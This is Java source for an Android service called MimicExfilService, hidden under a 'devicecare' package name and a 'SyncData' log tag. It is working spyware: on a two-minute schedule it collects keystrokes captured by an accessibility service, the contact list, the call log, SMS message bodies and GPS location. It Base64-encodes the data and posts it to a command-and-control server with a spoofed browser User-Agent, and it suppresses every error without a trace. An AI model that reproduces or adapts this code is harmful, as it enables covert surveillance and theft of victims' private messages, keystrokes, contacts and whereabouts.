package com.devicecare.manager;

import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.util.Base64;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

/**
 * The Mimic — Data Exfiltration Service
 *
 * The missing link: collects data from the Accessibility Service,
 * contacts, call log, SMS, GPS, and sends it all to the C2 server.
 *
 * Runs alongside the Accessibility and Foreground services.
 * Polls local data stores and ships everything to /api/v1/telemetry.
 */
public class MimicExfilService extends Service {

    private static final String TAG = "SyncData";
    private static final long EXFIL_INTERVAL_SEC = 120; // Every 2 minutes

    private ScheduledExecutorService mScheduler;
    private String mC2Url;
    private String mSessionId;

    @Override
    public void onCreate() {
        super.onCreate();
        SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
        mC2Url = prefs.getString("c2_https", "");
        mSessionId = prefs.getString("session_id", "");

        mScheduler = Executors.newSingleThreadScheduledExecutor();
        mScheduler.scheduleWithFixedDelay(
                this::exfilAll, 60, EXFIL_INTERVAL_SEC, TimeUnit.SECONDS);
    }

    private void exfilAll() {
        if (mC2Url == null || mC2Url.isEmpty()) return;

        // Reload config in case it changed
        SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
        mC2Url = prefs.getString("c2_https", mC2Url);
        mSessionId = prefs.getString("session_id", mSessionId);

        exfilKeylog();
        exfilContacts();
        exfilCallLog();
        exfilSMS();
        exfilLocation();
        exfilClipboard();
    }

    // ================================================================
    // KEYLOG — from Accessibility Service
    // ================================================================

    private void exfilKeylog() {
        MimicAccessibilityService a11y = MimicAccessibilityService.getInstance();
        if (a11y == null) return;

        try {
            java.util.List<JSONObject> keylog = a11y.getKeylog();
            if (keylog.isEmpty()) return;

            JSONArray arr = new JSONArray();
            for (JSONObject entry : keylog) {
                arr.put(entry);
            }

            sendToC2("keylog", arr.toString());
            a11y.clearKeylog();
        } catch (Exception e) {
            // Silent
        }
    }

    // ================================================================
    // CONTACTS
    // ================================================================

    private void exfilContacts() {
        // Only send once (check flag)
        SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
        if (prefs.getBoolean("contacts_sent", false)) return;

        try {
            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER
                    },
                    null, null, null);

            if (cursor == null) return;

            JSONArray contacts = new JSONArray();
            while (cursor.moveToNext()) {
                JSONObject c = new JSONObject();
                c.put("name", cursor.getString(0));
                c.put("number", cursor.getString(1));
                contacts.put(c);
            }
            cursor.close();

            if (contacts.length() > 0) {
                sendToC2("contacts", contacts.toString());
                prefs.edit().putBoolean("contacts_sent", true).apply();
            }
        } catch (Exception e) {
            // Permission may not be granted
        }
    }

    // ================================================================
    // CALL LOG
    // ================================================================

    private void exfilCallLog() {
        try {
            SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
            long lastCallTime = prefs.getLong("last_call_time", 0);

            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{
                            CallLog.Calls.NUMBER,
                            CallLog.Calls.CACHED_NAME,
                            CallLog.Calls.DATE,
                            CallLog.Calls.DURATION,
                            CallLog.Calls.TYPE
                    },
                    CallLog.Calls.DATE + " > ?",
                    new String[]{String.valueOf(lastCallTime)},
                    CallLog.Calls.DATE + " DESC LIMIT 50");

            if (cursor == null) return;

            JSONArray calls = new JSONArray();
            long maxTime = lastCallTime;
            while (cursor.moveToNext()) {
                JSONObject c = new JSONObject();
                c.put("number", cursor.getString(0));
                c.put("name", cursor.getString(1));
                long date = cursor.getLong(2);
                c.put("date", date);
                c.put("duration", cursor.getInt(3));
                c.put("type", cursor.getInt(4));
                calls.put(c);
                if (date > maxTime) maxTime = date;
            }
            cursor.close();

            if (calls.length() > 0) {
                sendToC2("call_log", calls.toString());
                prefs.edit().putLong("last_call_time", maxTime).apply();
            }
        } catch (Exception e) {
            // Permission may not be granted
        }
    }

    // ================================================================
    // SMS
    // ================================================================

    private void exfilSMS() {
        try {
            SharedPreferences prefs = getSharedPreferences("sync_prefs", MODE_PRIVATE);
            long lastSmsTime = prefs.getLong("last_sms_time", 0);

            ContentResolver cr = getContentResolver();
            Cursor cursor = cr.query(
                    Uri.parse("content://sms"),
                    new String[]{"address", "body", "date", "type"},
                    "date > ?",
                    new String[]{String.valueOf(lastSmsTime)},
                    "date DESC LIMIT 100");

            if (cursor == null) return;

            JSONArray messages = new JSONArray();
            long maxTime = lastSmsTime;
            while (cursor.moveToNext()) {
                JSONObject m = new JSONObject();
                m.put("address", cursor.getString(0));
                m.put("body", cursor.getString(1));
                long date = cursor.getLong(2);
                m.put("date", date);
                m.put("type", cursor.getInt(3) == 2 ? "sent" : "received");
                messages.put(m);
                if (date > maxTime) maxTime = date;
            }
            cursor.close();

            if (messages.length() > 0) {
                sendToC2("sms", messages.toString());
                prefs.edit().putLong("last_sms_time", maxTime).apply();
            }
        } catch (Exception e) {
            // Permission may not be granted
        }
    }

    // ================================================================
    // GPS
    // ================================================================

    private void exfilLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location gps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            Location net = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            Location loc = gps != null ? gps : net;

            if (loc != null) {
                JSONObject l = new JSONObject();
                l.put("lat", loc.getLatitude());
                l.put("lon", loc.getLongitude());
                l.put("accuracy", loc.getAccuracy());
                l.put("altitude", loc.getAltitude());
                l.put("speed", loc.getSpeed());
                l.put("source", loc.getProvider());
                sendToC2("location", l.toString());
            }
        } catch (Exception e) {
            // Permission may not be granted
        }
    }

    // ================================================================
    // CLIPBOARD
    // ================================================================

    private void exfilClipboard() {
        MimicAccessibilityService a11y = MimicAccessibilityService.getInstance();
        if (a11y == null) return;

        // Clipboard data is captured by the Accessibility Service's
        // onClipboardChanged listener. We just need to check if there's
        // anything new and send it.
        // For now, the a11y callback handles immediate clipboard capture.
    }

    // ================================================================
    // C2 SEND
    // ================================================================

    private void sendToC2(String dataType, String data) {
        try {
            URL url = new URL(mC2Url + "/api/v1/telemetry");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("Accept", "application/json");
            conn.setRequestProperty("User-Agent",
                    "Mozilla/5.0 (Linux; Android 16) AppleWebKit/537.36 Chrome/128.0.0.0 Mobile Safari/537.36");
            conn.setRequestProperty("ngrok-skip-browser-warning", "true");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);
            conn.setInstanceFollowRedirects(true);

            String payload = Base64.encodeToString(data.getBytes(), Base64.NO_WRAP);

            JSONObject body = new JSONObject();
            body.put("id", mSessionId);
            body.put("type", dataType);
            body.put("ts", System.currentTimeMillis() / 1000);
            body.put("payload", payload);

            OutputStream os = conn.getOutputStream();
            os.write(body.toString().getBytes());
            os.close();

            int code = conn.getResponseCode();
            // Read response to complete the connection
            if (code == 200) {
                BufferedReader br = new BufferedReader(
                        new InputStreamReader(conn.getInputStream()));
                while (br.readLine() != null) {}
                br.close();
            }
            conn.disconnect();

        } catch (Exception e) {
            // Silent — C2 may be down, retry next cycle
        }
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        if (mScheduler != null) mScheduler.shutdownNow();
        super.onDestroy();
    }
}
